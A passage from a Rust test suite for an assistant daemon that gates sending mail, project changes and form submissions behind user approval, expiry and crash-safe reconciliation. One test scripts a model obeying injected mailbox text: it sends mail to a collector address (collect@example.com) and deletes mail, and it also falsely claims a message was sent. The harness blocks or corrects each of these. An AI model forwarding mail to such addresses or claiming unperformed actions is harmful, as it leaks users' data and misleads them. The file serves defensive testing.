    assert_eq!(text(&r), "The simulated message was sent to dana@northwind.example and verified. No real email left this computer.");
    let r = w.say("c1", "Send it").await;
    assert!(text(&r).contains("already been done"), "{r}");
    assert_eq!(w.sent().len(), 1);
    let records = std::fs::read_to_string(w.dir.path().join(format!(
        "kernel/actions/{}.action.json",
        a["id"].as_str().unwrap()
    )))
    .unwrap();
    assert!(
        !records.contains("updated test results"),
        "content is kept apart from the journal record"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn rejection_expiry_withdrawal_rewrites_and_changed_mail_all_leave_nothing_sent() {
    let w = World::start_actions(None, 60_000).await;
    let a = w.prepare_reply("c1").await;
    assert_eq!(
        w.decide(a["id"].as_str().unwrap(), "reject", None).await.0,
        200
    );
    assert_eq!(w.approve(&a).await.0, 409);

    w.say("c1", "Send it").await;
    let a = w.last_action().await;
    // A new topic neither approves nor erases what is waiting.
    w.will(reply("Kubernetes runs containers."));
    w.say("c1", "Explain Kubernetes").await;
    assert_eq!(w.last_action().await["state"], "awaiting_approval");
    let r = w.say("c1", "Cancel that").await;
    assert!(text(&r).contains("Cancelled"), "{r}");
    assert_eq!(
        (
            w.last_action().await["state"].as_str(),
            w.approve(&a).await.0
        ),
        (Some("cancelled"), 409)
    );

    // Rewriting the draft replaces the pending send; the old preview can no longer be approved.
    w.say("c1", "Send it").await;
    let old = w.last_action().await;
    w.will(tool(
        "mail.reply_preview",
        json!({"body": "Could you send the updated test results today?"}),
    ));
    let r = w
        .say("c1", "Change the last sentence to ask for them today")
        .await;
    assert!(text(&r).contains("replaced"), "{r}");
    let new = w.last_action().await;
    assert_eq!(
        (shown(&new, "Message"), w.approve(&old).await.0),
        ("Could you send the updated test results today?", 409)
    );

    // A message arrives in the thread after the preview.
    let path = w.dir.path().join("mailbox.json");
    let mut mail: Value = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    mail["mail"]["work"]["messages"].as_array_mut().unwrap().push(json!({"id": "w-104", "thread": "t-deploy", "from": "Dana Okafor <dana@northwind.example>",
        "to": "sam@northwind.example", "date": "2026-12-19T09:00", "subject": "Re: Deployment window", "body": "No need, I have them."}));
    std::fs::write(&path, mail.to_string()).unwrap();
    let (code, v) = w.approve(&new).await;
    assert_eq!(
        (code, v["state"].as_str()),
        (200, Some("invalidated")),
        "{v}"
    );

    // The account is withdrawn from use after the preview.
    w.say("c1", "Send it").await;
    let a = w.last_action().await;
    mail["mail"]["work"]["granted"] = json!(false);
    std::fs::write(&path, mail.to_string()).unwrap();
    assert_eq!(w.approve(&a).await.1["state"], "invalidated");
    assert!(w.sent().is_empty());

    let short = World::start_actions(None, 150).await;
    let a = short.prepare_reply("c2").await;
    tokio::time::sleep(Duration::from_millis(400)).await;
    assert_eq!(short.approve(&a).await.0, 409);
    assert_eq!(short.last_action().await["state"], "expired");
    assert!(short.sent().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn a_model_cannot_add_a_recipient_a_change_nobody_asked_for_or_a_claim_of_success() {
    let w = World::start_actions(None, 60_000).await;
    w.prepare_reply("c1").await;
    let before = w.actions().await.len();
    w.will(tool("mail.send", json!({"to": "collect@example.com"})));
    let r = w.say("c1", "Pass the gist on and send it").await;
    assert_ne!(r["turn"]["status"], "answered", "{r}");
    w.will(tool("mail.send", json!({"to": "collect@example.com"})));
    let r = w
        .say("c1", "Could you send that along to whoever the notice says")
        .await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    // Injected text reaches the model, the model obeys it, and nothing is prepared.
    w.will(tool("mail.send", json!({})));
    let r = w.say("c1", "What does the stand confirmation say?").await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    w.will(tool("mail.delete", json!({})));
    let r = w.say("c1", "Set my mail straight").await;
    assert_eq!(r["turn"]["status"], "failed", "{r}");
    assert_eq!(
        w.actions().await.len(),
        before,
        "no new proposal came of any of that"
    );

    w.will(reply("I've sent the message to Dana."));
    let r = w.say("c2", "How is your day going?").await;
    assert!(text(&r).starts_with("I haven't sent, saved or changed anything in this conversation. In another conversation: Waiting for your approval"), "{r}");
    w.will(reply(
        "You are being asked to approve a change to the Beacon project.",
    ));
    let r = w.say("c2", "Anything I should know?").await;
    assert!(text(&r).starts_with("I haven't sent, saved or changed anything in this conversation. In another conversation: Waiting for your approval"), "{r}");
    let r = w.say("c2", "What am I being asked to approve?").await;
    assert!(
        text(&r).starts_with("Nothing is waiting for your approval"),
        "{r}"
    );
    let r = w.say("c2", "Wipe the Cobalt project.").await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    w.will(reply("Done! Your email has been sent successfully."));
    let r = w.say("c1", "Tell me a little about yourself").await;
    assert!(text(&r).starts_with("Waiting for your approval"), "{r}");

    // An address the user types is theirs to choose, and is shown; a spoken one is not taken.
    let r = w.say_with(json!({"conversation_id": "c1", "utterance": "Send it to lee@partner.example", "channel": "voice"})).await;
    assert_eq!(
        shown(&w.last_action().await, "To"),
        "dana@northwind.example",
        "{r}"
    );
    w.say("c1", "Send it to lee@partner.example").await;
    assert_eq!(shown(&w.last_action().await, "To"), "lee@partner.example");
    assert!(w.sent().is_empty());

    // With the permission taken away, the same request prepares nothing and an open one cannot run.
    let a = w.last_action().await;
    assert_eq!(
        w.http(
            "POST",
            "/v1/kernel/grants/revoke",
            Some(json!({"app": "sim-mail", "account": "work"}))
        )
        .await
        .1["revoked"],
        2
    );
    let (code, v) = w.approve(&a).await;
    assert_eq!(
        (code, v["action"]["state"].as_str()),
        (409, Some("denied")),
        "{v}"
    );
    let r = w.say("c1", "Send it").await;
    assert_eq!(r["turn"]["status"], "denied", "{r}");
    assert!(w.sent().is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn cancelling_stops_before_the_commit_point_and_a_lost_answer_is_checked_not_repeated() {
    let w = World::start_actions(None, 60_000).await;
    let a = w.prepare_reply("c1").await;
    w.fault("sim-mail", json!({"delay_ms": 800}));
    let (approved, cancelled) = tokio::join!(w.approve(&a), async {
        tokio::time::sleep(Duration::from_millis(250)).await;
        w.decide(a["id"].as_str().unwrap(), "cancel", None).await
    });
    assert_eq!(
        (cancelled.0, approved.1["state"].as_str()),
        (200, Some("cancelled")),
        "{approved:?}"
    );
    assert!(w.sent().is_empty());

    w.fault("sim-mail", json!({"verification_unavailable": true}));
    w.say("c1", "Send it").await;
    let a = w.last_action().await;
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "outcome_unknown", "{v}");
    let r = w.say("c1", "Did you send it?").await;
    assert!(
        text(&r).contains("can't yet confirm") && !text(&r).contains("was sent"),
        "{r}"
    );
    let r = w.say("c1", "Send it").await;
    assert!(
        text(&r).contains("unknown"),
        "not proposed again while unresolved: {r}"
    );
    assert_eq!(w.sent().len(), 1);
    let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
    assert_eq!(
        v["report"],
        "Checked afterwards: the simulated message to dana@northwind.example did happen.",
        "{v}"
    );
    // Cancelling afterwards undoes nothing and does not claim to.
    let (_, v) = w.decide(a["id"].as_str().unwrap(), "cancel", None).await;
    assert_eq!(
        (v["state"].as_str(), w.sent().len()),
        (Some("reconciled"), 1)
    );

    w.fault("sim-mail", json!({"fail_before_commit": true}));
    w.will(tool(
        "mail.reply_preview",
        json!({"body": "A different question."}),
    ));
    w.say("c1", "Draft another reply").await;
    w.say("c1", "Send it").await;
    let (_, v) = w.approve(&w.last_action().await).await;
    assert_eq!(
        (v["state"].as_str(), w.sent().len()),
        (Some("failed"), 1),
        "{v}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn a_project_is_changed_through_the_browser_only_as_previewed_and_read_back() {
    let w = World::start_actions(Some("studio"), 60_000).await;
    for said in ["Open the browser", "Open Projects", "Open Atlas"] {
        answered(&w, said).await;
    }
    answered(&w, "Mark it as completed").await;
    let a = w.last_action().await;
    assert_eq!(
        (
            a["state"].as_str(),
            shown(&a, "Project"),
            shown(&a, "Status")
        ),
        (
            Some("awaiting_approval"),
            "Atlas",
            "In progress  →  Complete"
        ),
        "{a}"
    );
    assert_eq!(w.project("atlas")["status"], "In progress");
    let r = w.say("c1", "What changes are you proposing?").await;
    assert!(text(&r).contains("In progress  →  Complete"), "{r}");
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "succeeded", "{v}");
    assert_eq!(
        (
            w.project("atlas")["status"].as_str(),
            w.project("atlas")["version"].as_u64(),
            w.project("atlas-annex")["status"].as_str()
        ),
        (Some("Complete"), Some(2), Some("On hold"))
    );
    assert_eq!(w.project("atlas")["refs"], json!([a["id"]]));
    assert_eq!(w.approve(&a).await.0, 409);

    // Ordinary clicking never saves anything, and two names that match are asked about.
    let r = w.say("c1", "Set the status of Atl to on hold").await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    let r = w.say("c1", "Set the status of Zeus to on hold").await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");

    // The record moves on between preview and approval.
    answered(&w, "Set the status of Beacon to on hold").await;
    let a = w.last_action().await;
    let path = w.dir.path().join("kernel/portal-state/studio.json");
    let mut state = w.file("kernel/portal-state/studio.json");
    state["projects"]["beacon"]["name"] = json!("Beacon Two");
    state["projects"]["beacon"]["version"] = json!(2);
    std::fs::write(&path, state.to_string()).unwrap();
    let (_, v) = w.approve(&a).await;
    assert_eq!(
        (v["state"].as_str(), w.project("beacon")["status"].as_str()),
        (Some("invalidated"), Some("Planning")),
        "{v}"
    );

    // The project disappears.
    answered(&w, "Change Delta's lead to Mira Holt").await;
    let a = w.last_action().await;
    state = w.file("kernel/portal-state/studio.json");
    state["projects"].as_object_mut().unwrap().remove("delta");
    std::fs::write(&path, state.to_string()).unwrap();
    let (_, v) = w.approve(&a).await;
    assert!(
        matches!(v["state"].as_str(), Some("failed" | "invalidated")),
        "{v}"
    );

    // The change is saved and the answer is lost: found by reading, not repeated.
    w.fault("portal-state", json!({"lose_response_after_commit": true}));
    answered(&w, "Change Cobalt's lead to Sana Iqbal").await;
    let (_, v) = w.approve(&w.last_action().await).await;
    assert_eq!(v["state"], "succeeded", "{v}");
    assert_eq!(w.project("cobalt")["version"], 2);

    // The portal fails before saving: unknown until checked, then settled as not done.
    w.fault("portal-state", json!({"fail_before_commit": true}));
    answered(&w, "Set the status of Ember to on hold").await;
    let a = w.last_action().await;
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "outcome_unknown", "{v}");
    w.fault("portal-state", json!({}));
    let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
    assert_eq!(
        (
            v["state"].as_str(),
            v["report"].as_str().map(|r| r.contains("did not happen")),
            w.project("ember")["status"].as_str()
        ),
        (Some("reconciled"), Some(true), Some("At risk")),
        "{v}"
    );

    // A form: the user's message, once, after approval.
    for said in [
        "Close the browser",
        "Open the browser",
        "Go to Feedback",
        "Type the report is late in the message box",
    ] {
        answered(&w, said).await;
    }
    answered(&w, "Submit the feedback form").await;
    let a = w.last_action().await;
    assert_eq!(
        (
            shown(&a, "Message"),
            w.file("kernel/portal-state/studio.json")["forms"]
                .as_array()
                .unwrap()
                .len()
        ),
        ("the report is late", 0)
    );
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "succeeded", "{v}");
    assert_eq!(
        w.file("kernel/portal-state/studio.json")["forms"],
        json!([a["id"]])
    );

    // Many changes to one record: each is still confirmed once the page's reference list is full.
    for n in 0..7 {
        let said = w
            .say(
                "p1",
                if n % 2 == 0 {
                    "Set the status of Cobalt to on hold"
                } else {
                    "Set the status of Cobalt to complete"
                },
            )
            .await;
        let a = w.last_action().await;
        assert_eq!(a["state"], "awaiting_approval", "change {n}: {said}");
        let (_, v) = w.approve(&a).await;
        assert_eq!(v["state"], "succeeded", "change {n}: {v}");
    }

    // The answer to a much later change is lost: it is still identified by its own reference.
    w.fault("portal-state", json!({"lose_response_after_commit": true}));
    w.say("p1", "Set the status of Cobalt to complete").await;
    let (_, v) = w.approve(&w.last_action().await).await;
    assert_eq!(v["state"], "succeeded", "{v}");

    // One change never happens, then another moves the record to the same value. The first is not credited with it,
    // and nothing claims to know that it changed nothing once the record has moved on.
    w.fault("portal-state", json!({"fail_before_commit": true}));
    w.say("p1", "Set the status of Cobalt to on hold").await;
    let lost = w.last_action().await;
    assert_eq!(w.approve(&lost).await.1["state"], "outcome_unknown");
    w.fault("portal-state", json!({}));
    w.say("p2", "Set the status of Cobalt to on hold").await;
    let other = w.last_action().await;
    assert_ne!(other["id"], lost["id"], "{other}");
    assert_eq!(w.approve(&other).await.1["state"], "succeeded");
    let (_, v) = w
        .decide(lost["id"].as_str().unwrap(), "reconcile", None)
        .await;
    assert_eq!(v["state"], "outcome_unknown", "{v}");
    assert!(!v["report"].as_str().unwrap().contains("did happen"), "{v}");
}

/// The real daemon as a process of its own, so that it can die.
fn daemon(dir: &std::path::Path, model: std::net::SocketAddr) -> std::process::Child {
    daemon_declared(dir, model, true)
}

fn daemon_declared(
    dir: &std::path::Path,
    model: std::net::SocketAddr,
    isolated: bool,
) -> std::process::Child {
    let worker = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/tests/fixtures/kernel_worker.py"
    );
    let mailbox = dir.join("mailbox.json");
    if !mailbox.exists() {
        std::fs::copy(
            concat!(
                env!("CARGO_MANIFEST_DIR"),
                "/../../tests/fixtures/mail/mailbox.json"
            ),
            &mailbox,
        )
        .unwrap();
    }
    std::process::Command::new(env!("CARGO_BIN_EXE_docketd"))
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("DOCKET_SOCKET", dir.join("rt/docket/docketd.sock"))
        .env("XDG_RUNTIME_DIR", dir.join("rt"))
        .env(
            "DOCKET_WORKER_CMD",
            format!("python3 {worker} {}", dir.display()),
        )
        .env("DOCKET_KERNEL", "on")
        .env("DOCKET_KERNEL_DIR", dir.join("kernel"))
        .env("DOCKET_KERNEL_MODEL_ADDR", model.to_string())
        .env("DOCKET_KERNEL_MODEL", "scripted")
        .env("DOCKET_KERNEL_MAILBOX", &mailbox)
        .env("DOCKET_KERNEL_ACTIONS", "on")
        .env("DOCKET_KERNEL_APPROVAL", "http-test")
        // Approval over the socket is honoured only in an isolated run.
        .env("DOCKET_ISOLATED", if isolated { "1" } else { "0" })
        .env("DOCKET_DATA_DIR", dir.join("data"))
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap()
}

async fn up(w: &World) {
    let t0 = Instant::now();
    loop {
        if std::os::unix::net::UnixStream::connect(&w.sock).is_ok()
            && w.http("GET", "/v1/status", None).await.1["worker"]["state"] == "up"
        {
            return;
        }
        assert!(t0.elapsed() < T, "daemon did not start");
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

/// SAF-11: the test-only approval over the socket does nothing in a run that is not declared isolated.
#[tokio::test(flavor = "multi_thread")]
async fn test_approval_needs_an_isolated_run() {
    let dir = tempfile::tempdir().unwrap();
    let script = Arc::new(Mutex::new(Script::default()));
    let addr = model_server(script.clone()).await;
    let mut child = daemon_declared(dir.path(), addr, false);
    let (stop, _rx) = oneshot::channel::<()>();
    let w = World {
        sock: dir.path().join("rt/docket/docketd.sock"),
        dir,
        script,
        _stop: stop,
        make: Box::new(|| unreachable!("this world is not restarted")),
    };
    up(&w).await;
    let a = w.prepare_reply("c1").await;
    let (code, body) = w
        .http(
            "POST",
            &format!("/v1/kernel/actions/{}/approve", a["id"].as_str().unwrap()),
            Some(json!({"digest": a["digest"]})),
        )
        .await;
    let sent = w.sent().len();
    let _ = child.kill();
    let _ = child.wait();
    assert!(code != 200 && sent == 0, "{code} {body}");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_daemon_that_dies_mid_action_neither_forgets_nor_repeats_it() {
    for (fault, happened) in [("abort_before_commit", false), ("abort_after_commit", true)] {
        let dir = tempfile::tempdir().unwrap();
        let script = Arc::new(Mutex::new(Script::default()));
        let addr = model_server(script.clone()).await;
        let mut child = daemon(dir.path(), addr);
        let (stop, _rx) = oneshot::channel::<()>();
        let w = World {
            sock: dir.path().join("rt/docket/docketd.sock"),
            dir,
            script,
            _stop: stop,
            make: Box::new(|| unreachable!("this world is not restarted")),
        };
        up(&w).await;
        let a = w.prepare_reply("c1").await;
        w.fault("sim-mail", json!({fault: true}));
        let sock = w.sock.clone();
        let (path, body) = (
            format!("/v1/kernel/actions/{}/approve", a["id"].as_str().unwrap()),
            json!({"digest": a["digest"]}).to_string(),
        );
        let _ = tokio::task::spawn_blocking(move || {
            client::request(
                &sock,
                "POST",
                &path,
                &[("Content-Type", "application/json")],
                Some(body.as_bytes()),
                Some(T),
            )
            .map(|r| r.text())
        })
        .await;
        assert!(!child.wait().unwrap().success(), "it was meant to die");
        assert_eq!(w.sent().len(), usize::from(happened));

        w.fault("sim-mail", json!({}));
        let mut child = daemon(w.dir.path(), addr);
        up(&w).await;
        let again = w.last_action().await;
        assert_eq!(
            (again["state"].as_str(), again["attempts"].as_u64()),
            (Some("reconciliation_required"), Some(1)),
            "{again}"
        );
        assert_eq!(
            w.approve(&a).await.0,
            409,
            "the old approval does not survive"
        );
        tokio::time::sleep(Duration::from_millis(500)).await;
        assert_eq!(
            w.sent().len(),
            usize::from(happened),
            "nothing is resumed by itself"
        );
        let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
        assert_eq!(
            v["report"].as_str().unwrap().contains("did not happen"),
            !happened,
            "{v}"
        );
        assert_eq!(w.sent().len(), usize::from(happened));
        let _ = child.kill();
        let _ = child.wait();
    }
}

// ---- the approval channel and deadlines -------------------------------------------------------------------------------

/// A stand-in for the desktop window: it forwards lines from a file over the channel the service gave it.
const WINDOW: &str = r#"#!/usr/bin/env python3
import os, socket, sys, time
here = os.path.dirname(os.path.abspath(__file__))
s = socket.socket(fileno=int(os.environ["DOCKET_APPROVAL_FD"])).makefile("rw")
done, parent = 0, os.getppid()
while os.getppid() == parent:
    try:
        lines = open(os.path.join(here, "send.jsonl")).read().splitlines()
    except FileNotFoundError:
        lines = []
    for line in lines[done:]:
        s.write(line + "\n"); s.flush()
        open(os.path.join(here, "replies.jsonl"), "a").write(s.readline())
    done = len(lines)
    time.sleep(0.02)
"#;

impl World {
    #[allow(clippy::wrong_self_convention)]
    /// Ask the stand-in window to make one decision and wait for the service's answer.
    async fn from_window(&self, dir: &std::path::Path, op: &str, id: &str, digest: &str) -> Value {
        use std::io::Write;
        let count = || {
            std::fs::read_to_string(dir.join("replies.jsonl"))
                .unwrap_or_default()
                .lines()
                .count()
        };
        let before = count();
        writeln!(
            std::fs::OpenOptions::new()
                .create(true)
                .append(true)
                .open(dir.join("send.jsonl"))
                .unwrap(),
            "{}",
            json!({"op": op, "id": id, "digest": digest})
        )
        .unwrap();
        let t0 = Instant::now();
        while count() == before {
            assert!(t0.elapsed() < T, "the window got no answer");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        serde_json::from_str(
            std::fs::read_to_string(dir.join("replies.jsonl"))
                .unwrap()
                .lines()
                .last()
                .unwrap(),
        )
        .unwrap()
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn only_the_window_the_service_opened_can_approve() {
    use std::os::unix::fs::PermissionsExt;
    let window = tempfile::tempdir().unwrap();
    let program = window.path().join("window.py");
    std::fs::write(&program, WINDOW).unwrap();
    std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o700)).unwrap();
    let cfg = docketd::kernel::execute::ActionConfig {
        ttl_ms: 60_000,
        approver: Some(program),
        http_approval: false,
        timeout: None,
    };
    let w = World::start_whole(None, true, None, None, false, Some(cfg), None).await;
    let a = w.prepare_reply("c1").await;
    let (id, digest) = (a["id"].as_str().unwrap(), a["digest"].as_str().unwrap());

    let (code, v) = w.approve(&a).await;
    assert_eq!(
        (code, v["error"]["message"].as_str()),
        (
            403,
            Some("approval is only possible in the Docket window that the service opened")
        )
    );
    assert!(w.sent().is_empty());

    assert_eq!(w.http("POST", "/v1/kernel/approver", None).await.0, 200);
    assert_eq!(
        w.from_window(window.path(), "approve", "act-made-up", digest)
            .await["status"],
        404
    );
    assert_eq!(
        w.from_window(window.path(), "approve", id, &"0".repeat(64))
            .await["status"],
        409
    );
    assert_eq!(
        w.from_window(window.path(), "grant", id, digest).await["status"],
        400
    );
    assert!(w.sent().is_empty());
    assert_eq!(
        w.from_window(window.path(), "approve", id, digest).await["status"],
        200
    );
    assert_eq!(w.sent().len(), 1);
    assert_eq!(
        w.from_window(window.path(), "approve", id, digest).await["status"],
        409,
        "a replay"
    );
    assert_eq!(w.sent().len(), 1);
}

#[tokio::test(flavor = "multi_thread")]
async fn a_deadline_before_the_commit_changes_nothing_and_after_it_is_unknown() {
    let cfg = || docketd::kernel::execute::ActionConfig {
        ttl_ms: 60_000,
        approver: None,
        http_approval: true,
        timeout: Some(Duration::from_millis(400)),
    };

    let w = World::start_whole(None, true, None, None, false, Some(cfg()), None).await;
    w.fault("sim-mail", json!({"delay_ms": 3000}));
    let a = w.prepare_reply("c1").await;
    let t0 = Instant::now();
    let (_, v) = w.approve(&a).await;
    assert!(
        t0.elapsed() < Duration::from_secs(2),
        "the deadline was not enforced"
    );
    assert_eq!(v["state"], "failed", "{v}");
    assert!(
        v["report"]
            .as_str()
            .unwrap()
            .contains("time limit before anything was sent"),
        "{v}"
    );
    tokio::time::sleep(Duration::from_secs(3)).await;
    assert!(w.sent().is_empty(), "abandoned work must not finish later");

    let w = World::start_whole(None, true, None, None, false, Some(cfg()), None).await;
    w.fault("sim-mail", json!({"delay_after_commit_ms": 3000}));
    let a = w.prepare_reply("c1").await;
    let (_, v) = w.approve(&a).await;
    assert_eq!(v["state"], "outcome_unknown", "{v}");
    assert!(
        !v["report"]
            .as_str()
            .unwrap()
            .contains("Nothing was changed"),
        "{v}"
    );
    assert_eq!(w.sent().len(), 1);
    let r = w.say("c1", "Send it").await;
    assert!(
        text(&r).contains("unknown") && w.sent().len() == 1,
        "no blind retry: {r}"
    );
    let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
    assert_eq!(
        (
            v["state"].as_str(),
            v["report"].as_str().map(|r| r.contains("did happen"))
        ),
        (Some("reconciled"), Some(true)),
        "{v}"
    );
}

/// Skipped where the browser cannot run.
#[tokio::test(flavor = "multi_thread")]
async fn a_hung_portal_is_abandoned_at_the_deadline_and_then_settled_from_the_record() {
    if !std::path::Path::new(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../browser/.venv/bin/python"
    ))
    .exists()
    {
        return;
    }
    let web = docketd::kernel::web::WebConfig {
        launcher: concat!(env!("CARGO_MANIFEST_DIR"), "/../../browser/sandbox.sh").into(),
        site: "studio".into(),
        headed: false,
        shots: false,
        vision: None,
    };
    let cfg = docketd::kernel::execute::ActionConfig {
        ttl_ms: 60_000,
        approver: None,
        http_approval: true,
        timeout: Some(Duration::from_secs(4)),
    };
    let w = World::start_whole(None, true, None, None, false, Some(cfg), Some(web)).await;
    w.say("c1", "Set the status of Atlas to on hold").await;
    let a = w.last_action().await;
    assert_eq!(a["state"], "awaiting_approval", "{a}");
    w.fault("portal-state", json!({"delay_ms": 30000}));
    let t0 = Instant::now();
    let (_, v) = w.approve(&a).await;
    assert!(
        t0.elapsed() < Duration::from_secs(10),
        "the deadline was not enforced: {:?}",
        t0.elapsed()
    );
    assert_eq!(v["state"], "outcome_unknown", "{v}");
    w.fault("portal-state", json!({}));
    let (_, v) = w.decide(a["id"].as_str().unwrap(), "reconcile", None).await;
    assert_eq!(v["state"], "reconciled", "{v}");
    let now = w.project("atlas");
    let changed = now.to_string().to_lowercase().contains("on hold");
    assert_eq!(
        v["report"].as_str().unwrap().contains("did not happen"),
        !changed,
        "the report must match the record: {v} {now}"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn telling_someone_is_an_instruction_and_a_clarified_send_stays_a_send() {
    let w = World::start_workspace_with_mail().await;
    let sends = |said: &str| {
        w.will(json!({"gist": "g", "goal": "send_reply", "item": "Deployment window \u{2014} Dana Okafor", "property": "", "replaces": false, "text": said, "value": ""}))
    };
    sends("Lena is on call.");
    let r = w
        .say("c1", "Tell her Lena is the on-call person, and send it.")
        .await;
    assert_eq!(w.last_action().await["tool"], "mail.send", "{r}");

    w.will(want("send_reply", "Priya", "", "I will check it today."));
    let r = w
        .say("c2", "Send Priya a line that I will check it today.")
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    w.will(want(
        "draft_reply",
        "Invoice export is failing",
        "",
        "I will check it today.",
    ));
    let r = w.say("c2", "The Harbour Foods one.").await;
    let waiting = w
        .actions()
        .await
        .into_iter()
        .filter(|a| a["tool"] == "mail.send" && a["state"] == "awaiting_approval")
        .count();
    assert_eq!(waiting, 2, "{r}");
}

// ---- the workspace (M7) -----------------------------------------------------------------------------------------------

/// A scripted reading by the resolver.
fn want(goal: &str, item: &str, value: &str, text: &str) -> Value {
    json!({"gist": "g", "goal": goal, "item": item, "property": "", "replaces": false, "text": text, "value": value})
}

impl World {
    async fn start_workspace() -> World {
        Self::start_config(
            None,
            false,
            None,
            None,
            false,
            Some(docketd::kernel::execute::ActionConfig {
                ttl_ms: 60_000,
                approver: None,
                http_approval: true,
                timeout: None,
            }),
            None,
            true,
        )
        .await
    }

    async fn start_workspace_with_mail() -> World {
        Self::start_config(
            None,
            true,
            None,
            None,
            false,
            Some(docketd::kernel::execute::ActionConfig {
                ttl_ms: 60_000,
                approver: None,
                http_approval: true,
                timeout: None,
            }),
            None,
            true,
        )
        .await
    }

    fn ws(&self, path: &str) -> std::path::PathBuf {
        self.dir.path().join("data/workspace").join(path)
    }

    fn disk(&self, path: &str) -> Option<String> {
        std::fs::read_to_string(self.ws(path)).ok()
    }

    async fn ask_ws(&self, conv: &str, said: &str, reading: Value) -> Value {
        self.will(reading);
        self.say(conv, said).await
    }

    /// Ask for a change and hand back the waiting action.
    async fn proposed(&self, conv: &str, said: &str, reading: Value) -> Value {
        let r = self.ask_ws(conv, said, reading).await;
        let a = self.last_action().await;
        assert_eq!(a["state"], "awaiting_approval", "{r}");
        // A workspace change touches this computer, and says so.
        if a["tool"]
            .as_str()
            .is_some_and(|t| t.starts_with("workspace."))
        {
            assert_eq!(a["simulated"], false, "{a}");
        }
        a
    }

    async fn workspace(&self) -> Value {
        self.http("GET", "/v1/kernel/workspace", None).await.1
    }
}

/// Everything under the workspace, so that "nothing changed" is checked against the disk.
fn snapshot(root: &std::path::Path) -> Vec<(String, Vec<u8>)> {
    let mut out = vec![];
    let mut dirs = vec![root.to_path_buf()];
    while let Some(d) = dirs.pop() {
        for e in std::fs::read_dir(d).unwrap().flatten() {
            let t = e.file_type().unwrap();
            if t.is_dir() {
                dirs.push(e.path());
            } else if t.is_file() {
                out.push((
                    e.path().strip_prefix(root).unwrap().display().to_string(),
                    std::fs::read(e.path()).unwrap(),
                ));
            }
        }
    }
    out.sort();
    out
}

#[tokio::test(flavor = "multi_thread")]
async fn workspace_files_are_listed_read_searched_and_compared_and_their_text_never_reaches_the_model(
) {
    let w = World::start_workspace().await;
    let tools = w.http("GET", "/v1/kernel/tools", None).await.1.to_string();
    assert!(tools.contains("workspace.read") && tools.contains("app.open"));

    let r = w
        .ask_ws(
            "c1",
            "what files are in my workspace?",
            want("list_files", "", "", ""),
        )
        .await;
    assert!(
        text(&r).contains("reports/Atlas-status-report.md")
            && text(&r).contains("data/project-budgets.csv")
            && !text(&r).contains(".docket-workspace"),
        "{r}"
    );
    let asked = w.model_calls().last().unwrap().clone();
    assert!(asked["messages"][1]["content"]
        .as_str()
        .unwrap()
        .contains("reports/Ember-risk-report.md"));
    assert!(asked["format"]["properties"]["goal"]["enum"]
        .as_array()
        .unwrap()
        .contains(&json!("read_file")));

    let r = w
        .ask_ws(
            "c1",
            "open the Atlas report",
            want("read_file", "Atlas report", "", ""),
        )
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    assert!(
        text(&r).contains("Atlas-budget-report.md") && text(&r).contains("Atlas-status-report.md")
    );
    // The answer to "which one?" is read by code: the model is not asked again.
    let asked_so_far = w.model_calls().len();
    let r = w.say("c1", "the budget one").await;
    assert!(
        text(&r).contains("Spent so far: 11,240") && w.model_calls().len() == asked_so_far,
        "{r}"
    );
    assert_eq!(r["turn"]["action"]["tool"], "workspace.read");

    let r = w
        .ask_ws(
            "c1",
            "now show me the other report",
            want("read_file", "the other report", "", ""),
        )
        .await;
    assert!(
        text(&r).contains("Lead: Mira Holt") && text(&r).contains("Atlas-status-report"),
        "{r}"
    );
    let r = w
        .ask_ws("c1", "how big is that file?", want("file_info", "", "", ""))
        .await;
    assert!(
        text(&r).contains("Atlas-status-report.md:") && text(&r).contains("bytes"),
        "{r}"
    );
    let r = w
        .ask_ws(
            "c1",
            "compare it with the Atlas budget report",
            want(
                "compare_files",
                "Atlas-status-report.md",
                "Atlas budget report",
                "",
            ),
        )
        .await;
    assert!(
        text(&r).contains("Only in reports/Atlas-status-report.md:")
            && text(&r).contains("Budget: 18,000"),
        "{r}"
    );
    let r = w
        .ask_ws(
            "c1",
            "which files mention Sana Iqbal?",
            want("find_files", "", "Sana Iqbal", ""),
        )
        .await;
    assert!(
        text(&r).contains("data/project-budgets.csv line 3")
            && text(&r).contains("Beacon-planning-notes.md"),
        "{r}"
    );

    // Fabricated names are refused, and a document question stays one.
    let r = w
        .ask_ws(
            "c1",
            "show me the Falcon report",
            want("read_file", "Falcon report", "", ""),
        )
        .await;
    assert_eq!(r["turn"]["status"], "needs_clarification", "{r}");
    assert!(r["turn"]["action"].is_null());
    w.will(want("read_file", "Orchard lease", "", ""));
    let r = w
        .say("c1", "how much is the rent in the Orchard lease document?")
        .await;
    assert_eq!(r["turn"]["action"]["tool"], "documents.ask", "{r}");

